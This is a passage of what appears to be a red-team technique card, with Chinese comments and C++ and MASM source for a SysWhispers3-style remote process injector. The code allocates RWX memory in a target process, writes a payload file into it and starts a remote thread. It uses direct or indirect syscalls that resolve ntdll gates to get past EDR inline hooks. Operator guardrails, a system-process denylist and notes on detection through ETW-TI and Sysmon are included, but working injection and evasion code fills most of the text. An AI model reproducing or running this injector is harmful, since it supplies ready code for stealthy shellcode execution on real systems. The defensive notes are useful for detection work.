    if (mbi.Type != MEM_IMAGE || mbi.AllocationBase != static_cast<PVOID>(ntdll) ||  // 校验 MEM_IMAGE、分配基址等于 ntdll 且保护为 RX/RWX，避免落在跳板或私有内存
        (mbi.Protect != PAGE_EXECUTE_READ && mbi.Protect != PAGE_EXECUTE_READWRITE)) return false;
    const BYTE* p = reinterpret_cast<const BYTE*>(api);  // 目标桩入口与所在内存区域末尾，用于限定扫描范围
    const uintptr_t start = reinterpret_cast<uintptr_t>(api);
    const uintptr_t end = reinterpret_cast<uintptr_t>(mbi.BaseAddress) + mbi.RegionSize;  // 区域末尾 = BaseAddress + RegionSize
    info.api_rva = start - reinterpret_cast<uintptr_t>(ntdll);  // 记录导出 RVA（相对 ntdll 基址），供 gate.resolved 日志与 gate 地址计算
    info.clean = (p[0] == 0x4C && p[1] == 0x8B && p[2] == 0xD1 && p[3] == 0xB8);  // 干净态特征 4C 8B D1 B8：mov r10,rcx; mov eax,imm32
    info.hooked = (p[0] == 0xE9);  // E9 为近相对 jmp，通常表示入口 inline hook
    // Win10 TH2+ 常见 +0x12，早期 +0x8；仅在目标桩 +0x08..+0x40 内匹配 0F 05 C3。
    const size_t limit = static_cast<size_t>(std::min<uintptr_t>(start + 0x40, end) - start);  // 扫描上界取 start+0x40 与页区域末尾的较小值
    for (size_t i = 0x08; i + 2 < limit; ++i)  // 逐字节查找 syscall; ret 三字节序列
        if (p[i] == 0x0F && p[i + 1] == 0x05 && p[i + 2] == 0xC3) {
            info.syscall_offset = i; return true;  // 命中即记录偏移并返回成功
        }
    return false;  // 未找到合法 gate，拒绝执行且不回退直接 syscall
}
```
条件：见卡头前提；本段另需自备无害桩文件为 1 B–16 MiB；间接模式解析 gate 另需 `ntdll` 位于 System32、目标页为 `MEM_IMAGE` 且目标桩内含 `0F 05 C3`。
检测/噪声：读取本地桩文件可被文件审计记录；`GetModuleHandleW`/`GetProcAddress`/`VirtualQuery` 为只读查询，不改写 `ntdll`，不产生跨进程事件。

### 7. sw3card.cpp：gate 写入、目标护栏与 NTSTATUS 分类

本段实现 `set_gate`（写入单线程全局 `SW3_GateAddress` 并记 `gate.resolved`/`gate.reject`）、`is_protected_process`（`0x3D` 查询 PPL/受保护）、`is_denylisted_image`（系统关键映像名黑名单）与 `classify_ntstatus`/`ntstatus_hex`。输入为 API 名、进程句柄或 NTSTATUS，输出日志、全局 gate 与退出码分类；护栏命中或 gate 不可用返回 `false`/`3`，不回退直接 `syscall`。

```cpp
// sw3card.cpp 第 7/8 段：gate 写入、目标护栏与 NTSTATUS 分类
// set_gate：解析指定 ntdll!Nt* 并将目标桩内 syscall;ret 绝对地址写入全局 SW3_GateAddress。
// 输入 api_name，输出 gate.resolved 或 gate.reject 日志与全局 gate 槽；返回 true/false，
// false 时由调用方退出 3（E_VERIFY）；仅单线程调用，多线程交错会跳错 gate。
bool set_gate(const char* api_name) {
    GateInfo g;  // 只读解析结果暂存
    if (!resolve_gate(api_name, g)) {  // 解析失败记 gate.reject 并返回 false，不回退到直接 syscall
        emit_log("ERROR", "gate.reject", 3, std::string("ntdll gate unavailable: ") + api_name,
                 err_code("E_VERIFY", "no 0F 05 C3 in target stub"));
        return false;
    }
    char rva[24], off[8];  // 格式化 RVA 与 syscall 偏移供日志
    std::snprintf(rva, sizeof(rva), "%llx", static_cast<unsigned long long>(g.api_rva));
    std::snprintf(off, sizeof(off), "%zx", g.syscall_offset);
    emit_log("INFO", "gate.resolved", 0,  // 记录 api、rva、offset 与入口干净/挂钩态，不打印绝对地址
             std::string("api=") + api_name + " rva=0x" + rva + " offset=0x" + off +
             " entry=" + (g.clean ? "clean" : g.hooked ? "hooked" : "other"));
    SW3_GateAddress = static_cast<QWORD>(  // 计算 ntdll 基址 + api_rva + syscall_offset 并写入单线程全局槽
        reinterpret_cast<uintptr_t>(GetModuleHandleW(L"ntdll.dll")) + g.api_rva + g.syscall_offset);
    return true;
}
// is_protected_process：通过 NtQueryInformationProcess(0x3D) 检查目标是否为 PPL/受保护进程。
// 输入进程句柄 hProc；返回 true 表示 PS_PROTECTION.Type != 0（受保护），
// false 表示未受保护或查询不可用（此时记 WARN protection.ok 由操作者确认）。
bool is_protected_process(HANDLE hProc) {
    HMODULE ntdll = GetModuleHandleW(L"ntdll.dll");  // 取 ntdll 以解析 NtQueryInformationProcess
    if (!ntdll) return false;  // 模块缺失视为无法判定
    using Pfn = NTSTATUS (NTAPI *)(HANDLE, ULONG, PVOID, ULONG, PULONG);  // 声明与 ntdll 一致的查询函数原型
    auto fn = reinterpret_cast<Pfn>(GetProcAddress(ntdll, "NtQueryInformationProcess"));  // 运行时取导出地址，避免链接 ntdll.lib
    if (!fn) { emit_log("WARN", "protection.ok", 0, "guardrail query unavailable"); return false; }  // 查询 API 不可用时记 WARN 并放行，不阻断自建靶场进程
    struct PsProtection { BYTE Level; BYTE Flags[3]; } prot{};  // PS_PROTECTION：Level 低 3 位为 Type，其余为 Flags
    ULONG retlen = 0;  // 接收实际返回字节数
    NTSTATUS st = fn(hProc, kProcessProtectionInformation, &prot, sizeof(prot), &retlen);  // 信息类 0x3D = ProcessProtectionInformation
    return st >= 0 && retlen >= 1 && (prot.Level & 0x07u) != 0;  // Type != 0 即受保护/PPL
}
// is_denylisted_image：拒绝系统关键映像名。输入进程句柄，返回 true 表示查询失败或命中名单，
// false 表示允许的自建测试进程；查询完整映像名后小写化并取基名与静态名单精确比较。
bool is_denylisted_image(HANDLE hProc) {
    wchar_t buf[MAX_PATH]{}; DWORD size = MAX_PATH;  // 定长缓冲接收完整映像路径
    if (!QueryFullProcessImageNameW(hProc, 0, buf, &size)) return true;  // 查询失败按保守策略拒绝
    std::wstring lower(buf, size);  // 转小写做不区分大小写比较
    std::transform(lower.begin(), lower.end(), lower.begin(), [](wchar_t c) {  // 小写化 lambda
        return static_cast<wchar_t>(std::towlower(c));
    });
    const size_t slash = lower.find_last_of(L"\\/");  // 取最后一个分隔符后的文件名
    const std::wstring name = (slash == std::wstring::npos) ? lower : lower.substr(slash + 1);  // 无分隔符时整个字符串作为基名
    static const wchar_t* kDeny[] = {  // 常见系统关键进程名单，不含第三方进程名
        L"system", L"registry", L"memcompression", L"smss.exe", L"csrss.exe",
        L"wininit.exe", L"services.exe", L"lsass.exe", L"winlogon.exe",
        L"svchost.exe", L"lsaiso.exe", L"dwm.exe"
    };
    for (const wchar_t* d : kDeny) if (name == d) return true;  // 精确匹配基名即拒绝，避免仅前缀相同的文件名误判
    return false;  // 未命中名单
}
// NT_SUCCESS 为有符号 >= 0；把常见负 NTSTATUS 归入 D02 退出码与短码。
// classify_ntstatus：把失败 NTSTATUS 映射到 D02 退出码与短码。输入 st、输出 code；
// 返回 0/2/3/4：>=0 视为成功 E_OK；STATUS_ACCESS_DENIED 归 4（E_PERM）；
// 参数/句柄/短写/页保护/访问违例类归 3（E_VERIFY）；其余（如 NO_MEMORY）归 2（E_INTERNAL）。
int classify_ntstatus(NTSTATUS st, std::string& code) {
    if (st >= 0) { code = "E_OK"; return 0; }  // NT_SUCCESS 为有符号 >=0
    switch (static_cast<uint32_t>(st)) {  // 按 32 位无符号值匹配常见失败码
        case 0xC0000022: code = "E_PERM"; return 4;      // STATUS_ACCESS_DENIED
        case 0xC000000D: case 0xC0000008:                // INVALID_PARAMETER / INVALID_HANDLE
        case 0x8000000D: case 0xC0000045:                // PARTIAL_COPY / INVALID_PAGE_PROTECTION
        case 0xC0000005: code = "E_VERIFY"; return 3;    // ACCESS_VIOLATION
        default: code = "E_INTERNAL"; return 2;          // NO_MEMORY / CONFLICTING_ADDRESSES 等
    }
}
// ntstatus_hex：把 NTSTATUS 格式化为 0x 加 8 位大写十六进制文本。输入 st，返回字符串；
// 仅用于日志展示，不改变退出码归类，无失败分支。
std::string ntstatus_hex(NTSTATUS st) {
    char b[16]; std::snprintf(b, sizeof(b), "0x%08X", static_cast<uint32_t>(st)); return b;
}
```
条件：见卡头前提；本段另需 `ntdll` 已导出 `NtQueryInformationProcess`；间接模式每次调用前由单线程写入 `SW3_GateAddress`。
检测/噪声：无独立行为，随主流程（主流程 run、离线自检与间接模式调用）触发；`gate.resolved`/`gate.reject` 为本程序自产日志，不写系统内存。

### 8. sw3card.cpp：主流程 run 与程序入口

本段以 `run` 串联配置与 SSN/桩/gate 校验、`--selftest` 提前返回、`OpenProcess`、目标护栏与原生 AMD64 校验、三条原生调用（分配 RWX 页、写入并核对短写、创建远线程）、限时等待及 `VirtualFreeEx`/`CloseHandle` 清理，最后由 `wmain` 转发入口。成功返回 0；参数/路径错 1，权限拒绝 4，内部或等待超时 2，校验类失败与远线程非 0 退出 3；超时保留远程页不释放，由停止自建测试进程兜底。

```cpp
// sw3card.cpp 第 8/8 段：主流程 run 与程序入口
// run：主流程。输入 argc/argv，输出 stderr JSON Lines；返回 0–4。
// 串联四层配置合并、SSN 哨兵校验、桩文件读取、可选 gate 解析、--selftest 提前返回、
// OpenProcess、目标护栏与 AMD64 校验、NtAllocateVirtualMemory/NtWriteVirtualMemory/
// NtCreateThreadEx 三条原生调用、限时等待与远程页/句柄清理。
// 失败分支：配置/参数错 1，权限拒绝 4，内部/超时 2，校验类（SSN/gate/护栏/短写/异常退出码）3。
int run(int argc, wchar_t** argv) {
    Config cfg;  // 合并后的运行选项
    const int cr = load_config(argc, argv, cfg);  // 先完成四层配置解析与护栏校验
    if (cr == -1) { std::fputs(kUsage, stdout); return 0; }  // --help 打印用法后成功退出，不触碰配置与进程
    if (cr != 0) return cr;  // 配置失败原样返回 1 或 3
    if (cfg.selftest) emit_log("INFO", "selftest.begin", 0, "selftest started (no target modification)");  // 自检模式声明不修改任何目标
    if (!validate_ssns()) return 3;  // SSN 哨兵/范围/重复校验失败直接退出 3
    emit_log("INFO", "payload.load", 0, "reading stub file");  // 读取自备无害桩文件
    std::vector<BYTE> payload;  // 桩字节向量
    if (!read_payload(cfg.shellcode, payload)) {  // 桩缺失/空/超 16 MiB 时按模式区分短码：自检 E_NOT_FOUND(1)，正式运行 E_VERIFY(3)
        const bool st_mode = cfg.selftest;  // 自检模式把缺失归 E_NOT_FOUND
        emit_log("ERROR", "payload.load", st_mode ? 1 : 3, "stub missing, empty or >16MiB",
                 err_code(st_mode ? "E_NOT_FOUND" : "E_VERIFY", "stub file"));
        return st_mode ? 1 : 3;
    }
    emit_log("INFO", "payload.loaded", 0, "stub loaded: head=" + hex_head(payload),  // 记录桩长度与前 8 字节摘要，不打印完整内容
             static_cast<int>(payload.size()));
    if (cfg.mode == "indirect" && (!set_gate("NtAllocateVirtualMemory") ||  // 仅间接模式解析三个目标桩 gate；任一失败退出 3，不回退直接 syscall
                                   !set_gate("NtWriteVirtualMemory") ||
                                   !set_gate("NtCreateThreadEx"))) return 3;
    if (cfg.selftest) {  // 自检在此结束：不打开进程、不发起 syscall
        emit_log("INFO", "selftest.ok", 0, "config, SSN, stub and gates verified; no syscall issued");  // selftest.ok 仅汇总配置、SSN、桩与 gate 校验结果
        std::printf("selftest ok: mode=%s pid=%llu stub_bytes=%zu ssn=(%u,%u,%u)\n",  // stdout 输出一行自检摘要，含模式、PID、桩字节数与三个已注入 SSN
                    cfg.mode.c_str(), static_cast<unsigned long long>(cfg.pid), payload.size(),
                    SW3_SsnNtAllocateVirtualMemory, SW3_SsnNtWriteVirtualMemory, SW3_SsnNtCreateThreadEx);
        return 0;
    }
    HANDLE hProc = OpenProcess(kProcAccess, FALSE, cfg.pid);  // 以卡头 0x43A 权限打开自建测试进程；失败按 ERROR_ACCESS_DENIED 归 4，其余归 2
    if (!hProc) {
        const DWORD gle = GetLastError();  // 保留 Win32 错误码供日志
        const int rc = (gle == ERROR_ACCESS_DENIED) ? 4 : 2;  // 拒绝访问归 E_PERM(4)，其他归 E_INTERNAL(2)
        emit_log("ERROR", "openprocess.fail", rc, "OpenProcess failed",
                 err_code(rc == 4 ? "E_PERM" : "E_INTERNAL", "gle=" + std::to_string(gle)));
        return rc;
    }
    emit_log("INFO", "openprocess.ok", 0,  // 记录已打开 PID 与固定权限 0x43A
             "process opened: pid=" + std::to_string(cfg.pid) + " access=0x43A");
    int exit_rc = 0;  // 汇总失败退出码，默认成功
    std::string short_code = "E_OK";  // 汇总失败短码，供末尾 fatal 日志
    PVOID base = nullptr;  // 远程分配基址，供错误分支清理
    bool allocated = false, region_kept = false;  // allocated 标记是否需释放远程页；region_kept 标记超时保留
    do {  // do/while(false) 便于任一步失败后统一 break 到清理阶段
        if (is_denylisted_image(hProc) || is_protected_process(hProc)) {  // 先拒绝系统关键映像名与 PPL/受保护进程
            emit_log("ERROR", "target.reject", 3, "system-critical or protected/PPL target rejected",  // target.reject 记录护栏拒绝，退出 3
                     err_code("E_VERIFY", "target guardrail"));
            exit_rc = 3; break;  // 设置退出码并跳出主流程
        }
        emit_log("INFO", "protection.ok", 0, "target guardrails passed");  // 护栏通过后记录 protection.ok
        USHORT pm = 0, nm = 0, spm = 0, snm = 0;  // 分别接收目标与注入端的 native/effective 机器类型
        if (!IsWow64Process2(hProc, &pm, &nm) || !IsWow64Process2(GetCurrentProcess(), &spm, &snm)) {  // IsWow64Process2 同时取目标与当前进程架构；任一失败归 E_INTERNAL(2)
            emit_log("ERROR", "arch.fail", 2, "IsWow64Process2 failed", err_code("E_INTERNAL", "arch"));  // arch.fail 记录查询失败
            exit_rc = 2; break;
        }
        if (nm != IMAGE_FILE_MACHINE_AMD64 || snm != IMAGE_FILE_MACHINE_AMD64 ||  // 两端 native 与 effective 机器类型都必须是原生 AMD64（排除 WOW64/ARM64）
            pm != IMAGE_FILE_MACHINE_AMD64 || spm != IMAGE_FILE_MACHINE_AMD64) {
            emit_log("ERROR", "arch.fail", 3, "non-AMD64 or WOW64 target rejected",  // arch.fail 记录架构不符，按 E_VERIFY(3) 拒绝
                     err_code("E_VERIFY", "architecture mismatch"));
            exit_rc = 3; break;
        }
        emit_log("INFO", "arch.ok", 0, "injector and target are both native AMD64");  // 记录架构校验通过
        using PfnAlloc = NTSTATUS (NTAPI *)(HANDLE, PVOID*, ULONG_PTR, PSIZE_T, ULONG, ULONG);  // 三条原生调用的函数指针类型与 ntdll 原型一致
        using PfnWrite = NTSTATUS (NTAPI *)(HANDLE, PVOID, PVOID, SIZE_T, PSIZE_T);  // 第 5 个参数走 [rsp+0x28]，因此宽度必须为 SIZE_T/8 字节
        using PfnThread = NTSTATUS (NTAPI *)(PHANDLE, ACCESS_MASK, PVOID, HANDLE,
                                             PVOID, PVOID, ULONG, SIZE_T, SIZE_T, SIZE_T, PVOID);  // NtCreateThreadEx 11 参数，第 5–11 个参数占 [rsp+0x28]..[rsp+0x58]
        const bool ind = (cfg.mode == "indirect");  // 根据模式选择直接桩或间接桩
        PfnAlloc p_alloc = ind ? &SW3_NtAllocateVirtualMemory_Indirect : &SW3_NtAllocateVirtualMemory;  // 分配桩函数指针
        PfnWrite p_write = ind ? &SW3_NtWriteVirtualMemory_Indirect : &SW3_NtWriteVirtualMemory;  // 写入桩函数指针
        PfnThread p_thread = ind ? &SW3_NtCreateThreadEx_Indirect : &SW3_NtCreateThreadEx;  // 创建线程桩函数指针
        // 步骤 1：NtAllocateVirtualMemory（6 参数）。
        // rcx=ProcessHandle, rdx=&base, r8=ZeroBits(0), r9=&size,
        // [rsp+0x28]=MEM_COMMIT|MEM_RESERVE(0x3000), [rsp+0x30]=PAGE_EXECUTE_READWRITE(0x40)
        SIZE_T size = payload.size(), written = 0;  // 请求字节数取桩长度，written 接收内核实际写入字节数
        if (ind && !set_gate("NtAllocateVirtualMemory")) { exit_rc = 3; short_code = "E_VERIFY"; break; }  // 间接模式每次调用前写入对应 gate；失败退出 3
        const int64_t t0 = static_cast<int64_t>(GetTickCount64());  // 记录调用前 tick 以统计原生调用耗时
        NTSTATUS st = p_alloc(hProc, &base, 0, &size, MEM_COMMIT | MEM_RESERVE, PAGE_EXECUTE_READWRITE);  // 6 参数：&base 输入 nullptr 由系统选址，MEM_COMMIT|MEM_RESERVE(0x3000)，PAGE_EXECUTE_READWRITE(0x40)
        const int64_t dt = static_cast<int64_t>(GetTickCount64()) - t0;  // 计算本次原生调用耗时
        if (st < 0 || !base) {  // 负 NTSTATUS 或 base 仍为空均视为失败
            exit_rc = (st < 0) ? classify_ntstatus(st, short_code) : 2;  // 负状态按 classify_ntstatus 归类，成功但无基址归 2/E_INTERNAL
            if (st >= 0) short_code = "E_INTERNAL";  // 成功无基址的兜底短码
            emit_log("ERROR", "alloc.fail", exit_rc,  // alloc.fail 记录十六进制 NTSTATUS、短码与耗时
                     "NtAllocateVirtualMemory failed: ntstatus=" + ntstatus_hex(st),
                     err_code(short_code.c_str(), "alloc"), -1, dt);
            base = nullptr; break;  // 失败时清空基址并跳出，进入统一清理
        }
        allocated = true;  // 标记远程页已分配，后续失败由清理段释放
        emit_log("INFO", "alloc.ok", 0,  // alloc.ok 记录 NTSTATUS、按页取整后的 region_size 与 0x40 保护
                 "NtAllocateVirtualMemory: ntstatus=" + ntstatus_hex(st) +
                 " region_size=" + std::to_string(size) + " protect=0x40", -1, dt);
        // 步骤 2：NtWriteVirtualMemory（5 参数）。
        // rcx=ProcessHandle, rdx=base, r8=payload.data(), r9=payload.size(), [rsp+0x28]=&written
        if (ind && !set_gate("NtWriteVirtualMemory")) { exit_rc = 3; short_code = "E_VERIFY"; break; }  // 间接模式在写入前切换 gate；失败退出 3
        st = p_write(hProc, base, const_cast<BYTE*>(payload.data()), payload.size(), &written);  // 5 参数：目标基址 base、本地桩缓冲、桩长度与 &written（指针，不可为 nullptr）
        if (st < 0 || written != payload.size()) {  // 负 NTSTATUS 或 written != payload.size() 均视为失败（含静默短写）
            exit_rc = (st < 0) ? classify_ntstatus(st, short_code) : 3;  // 短写归 3/E_VERIFY，负状态按 classify_ntstatus 归类
            if (st >= 0) short_code = "E_VERIFY";  // 短写兜底短码
            emit_log("ERROR", "write.fail", exit_rc,  // write.fail 记录 NTSTATUS、实际写入字节数与短码
                     "NtWriteVirtualMemory failed: ntstatus=" + ntstatus_hex(st) +
                     " written=" + std::to_string(written),
                     err_code(short_code.c_str(), "write or short write"), static_cast<int>(written));  // 传入 written 作为日志 bytes 字段
            break;
        }
        emit_log("INFO", "write.ok", 0,  // write.ok 记录成功状态与写入字节数
                 "NtWriteVirtualMemory: ntstatus=" + ntstatus_hex(st) +
                 " written=" + std::to_string(written), static_cast<int>(written));
        // 步骤 3：NtCreateThreadEx（11 参数，栈参数自 [rsp+0x28] 起）。
        // StartRoutine 与 Argument 均为 base；CreateFlags=0 不挂起；默认栈与属性列表。
        HANDLE hThread = nullptr;  // 接收新建远线程句柄
        if (ind && !set_gate("NtCreateThreadEx")) { exit_rc = 3; short_code = "E_VERIFY"; break; }  // 间接模式在创建线程前切换 gate；失败退出 3
        st = p_thread(&hThread, kThrAllAccess, nullptr, hProc, base, base, 0, 0, 0, 0, nullptr);  // 11 参数：StartRoutine 与 Argument 均传 base，CreateFlags=0 不挂起，默认栈与属性列表
        if (st < 0 || !hThread) {  // 负 NTSTATUS 或 hThread 为空均失败
            exit_rc = (st < 0) ? classify_ntstatus(st, short_code) : 2;  // 负状态按 classify_ntstatus 归类，成功但无句柄归 2/E_INTERNAL
            if (st >= 0) short_code = "E_INTERNAL";  // 成功无句柄的兜底短码
            emit_log("ERROR", "thread.create_fail", exit_rc,  // thread.create_fail 记录 NTSTATUS 与短码
                     "NtCreateThreadEx failed: ntstatus=" + ntstatus_hex(st),
                     err_code(short_code.c_str(), "create thread"));
            break;
        }
        emit_log("INFO", "thread.created", 0,  // thread.created 记录成功状态与 create_flags=0x0
                 "NtCreateThreadEx: ntstatus=" + ntstatus_hex(st) + " create_flags=0x0");
        // 限时等待而非 INFINITE；超时保留远程页，避免释放仍在执行的代码。
        emit_log("INFO", "thread.wait", 0, "waiting for remote thread: ms=" + std::to_string(cfg.wait_ms));  // 限时等待而非 INFINITE，避免测试进程残留
        const DWORD w = WaitForSingleObject(hThread, cfg.wait_ms);  // 等待远线程在 wait_ms 内结束
        if (w == WAIT_TIMEOUT || w == WAIT_FAILED) {  // 超时或等待失败退出 2/E_TIMEOUT，并保留远程页
            exit_rc = 2; short_code = "E_TIMEOUT"; region_kept = true;  // region_kept=true 阻止清理阶段释放仍可能执行的代码页
            emit_log("ERROR", "thread.timeout", 2, "remote thread did not exit in time; region kept",  // thread.timeout 记录等待结果
                     err_code("E_TIMEOUT", "wait=" + std::to_string(w)));
            CloseHandle(hThread); break;  // 先关闭线程句柄再跳出
        }
        DWORD code = 0;  // 接收远线程退出码
        if (!GetExitCodeThread(hThread, &code) || code == STILL_ACTIVE) {  // 退出码不可读或仍为 STILL_ACTIVE 视为异常
            exit_rc = 2; short_code = "E_INTERNAL";  // 归 2/E_INTERNAL
            emit_log("ERROR", "thread.exit_abnormal", 2, "exit code unavailable",  // thread.exit_abnormal 记录 GetExitCodeThread 失败
                     err_code("E_INTERNAL", "GetExitCodeThread"));
            CloseHandle(hThread); break;  // 关闭线程句柄并跳出
        }
        if (code != 0) {  // 无害桩（如 31 C0 C3）应返回 0；非 0 提示 SSN 或 ABI 有误
            exit_rc = 3; short_code = "E_VERIFY";  // 归 3/E_VERIFY
            emit_log("ERROR", "thread.exit_abnormal", 3, "stub exit code != 0: check SSN and ABI",  // thread.exit_abnormal 记录非 0 退出码
                     err_code("E_VERIFY", "code=" + std::to_string(code)));
        } else emit_log("INFO", "thread.exited", 0, "remote thread exited: code=0x0");  // 退出码 0 记 thread.exited
        CloseHandle(hThread);  // 确认线程结束后关闭线程句柄
    } while (false);
    // 仅确认线程已结束后释放远程页；清理走 Win32，避免增加第 4 个 SSN。
    if (allocated && !region_kept) {  // 仅在确认已分配且未因超时保留时释放远程页
        if (!VirtualFreeEx(hProc, base, 0, MEM_RELEASE))  // 清理走 Win32 VirtualFreeEx(MEM_RELEASE)，避免增加第 4 个 SSN
            emit_log("WARN", "cleanup.skip", 0,  // 释放失败记 WARN cleanup.skip，保留 Win32 错误码
                     "VirtualFreeEx failed: gle=" + std::to_string(GetLastError()));
        else emit_log("INFO", "cleanup.freed", 0, "remote region released");  // 释放成功记 cleanup.freed
    }
    CloseHandle(hProc);  // 关闭进程句柄
    if (exit_rc != 0) emit_log("ERROR", "fatal", exit_rc, "run failed", short_code);  // 汇总失败时写一条 fatal 日志，短码见 short_code
    return exit_rc;  // 返回 0–4 退出码
}
}  // namespace
int wmain(int argc, wchar_t** argv) { return run(argc, argv); }  // wmain：宽字符入口，直接转发到 run
```
条件：见卡头前提；本段另需目标为自建测试进程且具备卡头所列 `0x43A` 权限，`--selftest` 不打开进程；三个 `<SSN>` 须按目标 build 核对，间接模式依赖单线程 gate 槽。
检测/噪声：直接模式在自有 `.text` 产生 `4C 8B D1 B8`/`0F 05 C3` 序列与不在 ntdll 的 syscall 返回 RIP，InstrumentationCallback 与 ETW-TI 调用栈可见；间接模式跳过 `ntdll!Nt*` 入口 inline hook，但 ETW-TI、内核线程回调与 Sysmon 8/10 仍可能命中；进程打开与远线程创建可被 Sysmon 10/8 记录；本程序自产 `stderr` JSON Lines 属本机留痕，具体事件与字段见「对应检测观测」。

### 1. sw3stubs.asm：文件头、SSN 哨兵宏与导出数据

本段给出 `sw3stubs.asm` 的模板语义、栈约定与三个 `IFNDEF` 哨兵宏，并在 `.data` 段导出三个 SSN 常量与 `SW3_GateAddress`。输入为 `ml64 /DSSN_*=<SSN>` 编译期宏，输出为供 C++ 启动校验与间接跳转的链接符号；未注入时导出 `0xFFFFFFFF`，由 C++ 拒绝执行，不执行任何指令。

```asm
; sw3stubs.asm 第 1/3 段：文件头、SSN 哨兵宏与导出数据
; 本文件与 sw3card.cpp 配套：C++ 负责配置、护栏与 NTSTATUS 判读，本文件只提供 syscall 入口。
; 作为独立 MASM 翻译单元由 ml64 汇编为 sw3stubs.obj，再与 sw3card.cpp 一起链接。
; sw3stubs.asm — R-C2X-33：SysWhispers3 风格直接/间接系统调用桩（MASM x64, ml64）
; 汇编桩模板（清洗后的语义）：
;   直接：mov r10, rcx ; mov eax, <SSN> ; syscall ; ret
;   间接：mov r10, rcx ; mov eax, <SSN> ; mov r11, [rip+SW3_GateAddress] ; jmp r11
; <SSN> 由构建命令 /DSSN_NTALLOCATEVIRTUALMEMORY=<SSN> 等分别注入；未注入为 0xFFFFFFFF 哨兵。
; 栈约定：进入桩时 [rsp]=调用方返回地址、[rsp+0x28]=第 5 个参数，桩不改变 rsp。
; 注意：MSVC x64 不支持 __asm 内联汇编，也不支持裸函数内写内联汇编，故独立成 .asm 由 ml64 汇编。
; 三个宏用 IFNDEF 提供 0FFFFFFFFh 哨兵默认值：构建行 /D 注入时跳过 EQU，
; 未注入时导出哨兵供 C++ 启动校验拒绝，避免误用未核对的单一 SSN。
; 三个值须分别按目标 Windows build 的服务表核对且互不相同，否则可能命中错误服务。
; MASM 常量大小写不敏感，C++ 侧通过 .data 导出的变量而非宏值读取实值。
; 这里的 EQU 是汇编期立即数，不产生运行时内存访问。
IFNDEF SSN_NTALLOCATEVIRTUALMEMORY
SSN_NTALLOCATEVIRTUALMEMORY EQU 0FFFFFFFFh ; NtAllocateVirtualMemory 的 SSN 默认哨兵
ENDIF
IFNDEF SSN_NTWRITEVIRTUALMEMORY
SSN_NTWRITEVIRTUALMEMORY EQU 0FFFFFFFFh ; NtWriteVirtualMemory 的 SSN 默认哨兵
ENDIF
IFNDEF SSN_NTCREATETHREADEX
SSN_NTCREATETHREADEX EQU 0FFFFFFFFh ; NtCreateThreadEx 的 SSN 默认哨兵
ENDIF
; .data 段导出四个供 C++ 通过 extern "C" 访问的数据符号：
; 三个 DWORD SSN 常量供启动校验与 --selftest 摘要输出，
; QWORD SW3_GateAddress 供间接模式保存目标桩内 syscall;ret 绝对地址。
; 本段不执行任何指令，只在链接时满足 C++ 的外部符号引用，且永不改写 ntdll。
; 三个 DWORD 与 QWORD 按自然对齐排布，供 C++ 以同名 extern 变量按值读取。
; 这些符号仅用于本卡启动校验与间接跳转，不参与 ntdll 导出表或 SSN 恢复。
.data
; 导出给 C++ 做启动校验：若仍是 0FFFFFFFFh 说明构建时未注入 <SSN>，拒绝执行。
PUBLIC SW3_SsnNtAllocateVirtualMemory ; NtAllocateVirtualMemory 的 SSN 实值
SW3_SsnNtAllocateVirtualMemory DWORD SSN_NTALLOCATEVIRTUALMEMORY
PUBLIC SW3_SsnNtWriteVirtualMemory ; NtWriteVirtualMemory 的 SSN 实值
SW3_SsnNtWriteVirtualMemory DWORD SSN_NTWRITEVIRTUALMEMORY
PUBLIC SW3_SsnNtCreateThreadEx ; NtCreateThreadEx 的 SSN 实值
SW3_SsnNtCreateThreadEx DWORD SSN_NTCREATETHREADEX
; 间接模式的目标 ntdll!Nt* 内 syscall;ret 地址；单线程全局槽，每次调用前由 C++ 写入。
PUBLIC SW3_GateAddress ; 单线程全局槽：0 表示未设置，间接桩据此拒绝跳转
SW3_GateAddress QWORD 0 ; 初值 0，C++ 在每次间接调用前按目标 API 覆盖
```
条件：见卡头前提；本段另需 `ml64` 按构建行用 `/DSSN_*=<SSN>` 分别注入三个目标 build 已核对的 SSN，未注入时导出 `0xFFFFFFFF` 哨兵供 C++ 启动拒绝。
检测/噪声：无独立行为，随主流程（直接/间接桩执行）触发；本段只定义宏与导出数据，不执行 `syscall`。

### 2. sw3stubs.asm：直接模式三个系统调用桩

本段实现 `SW3_NtAllocateVirtualMemory`、`SW3_NtWriteVirtualMemory`、`SW3_NtCreateThreadEx` 三个直接模式 PROC：把第 1 个参数由 `rcx` 挪到 `r10`，把编译期 `<SSN>` 写入 `eax`，在自有 `.text` 执行 `syscall; ret`。输入遵循 Windows x64 ABI 且 `[rsp]`、`[rsp+0x28]` 保持不变，输出 `eax=NTSTATUS`；失败分支由 C++ `classify_ntstatus` 判读，桩内不处理。

```asm
; sw3stubs.asm 第 2/3 段：直接模式三个系统调用桩
; .code 段开始：以下六个 PROC 使用外部 C 链接，参数遵循 Windows x64 ABI，
; 桩内不分配栈帧、不修改 rsp，前 4 个参数走 rcx/rdx/r8/r9，
; 第 5 个及之后的参数留在调用方栈 [rsp+0x28] 起供内核读取。
.code
; 直接模式 1：NTSTATUS NTAPI SW3_NtAllocateVirtualMemory(
;   HANDLE ProcessHandle, PVOID* BaseAddress, ULONG_PTR ZeroBits,
;   PSIZE_T RegionSize, ULONG AllocationType, ULONG Protect)
; 6 参数：rcx/rdx/r8/r9 + [rsp+0x28]=AllocationType(0x3000) + [rsp+0x30]=Protect(0x40)
; 直接模式 1：在本模块 .text 执行 NtAllocateVirtualMemory 系统调用；
; 输出 eax=NTSTATUS 且 *base 为实际分配基址、*size 为按页取整大小。
; 失败分支：负 NTSTATUS 由 C++ classify_ntstatus 归类，本桩不做处理。
PUBLIC SW3_NtAllocateVirtualMemory
SW3_NtAllocateVirtualMemory PROC
    mov r10, rcx                          ; 参数1 ProcessHandle → r10；syscall 会破坏 rcx
    mov eax, SSN_NTALLOCATEVIRTUALMEMORY  ; <SSN> 编译期注入；KiServiceTable 下标 → eax
    syscall                               ; 直接：RIP 在本模块 .text，不经过 ntdll 桩入口
    ret                                   ; NTSTATUS 由 eax 返回；rsp 未改，调用方清栈参数
SW3_NtAllocateVirtualMemory ENDP
; 直接模式 2：在本模块 .text 执行 NtWriteVirtualMemory 系统调用；
; 输出 eax=NTSTATUS 与 *written；失败分支由 C++ 判读，
; 即便返回成功也由 C++ 核对 written == payload.size() 以捕获短写。
; 直接模式 2：NTSTATUS NTAPI SW3_NtWriteVirtualMemory(
;   HANDLE ProcessHandle, PVOID BaseAddress, PVOID Buffer,
;   SIZE_T NumberOfBytesToWrite, PSIZE_T NumberOfBytesWritten)
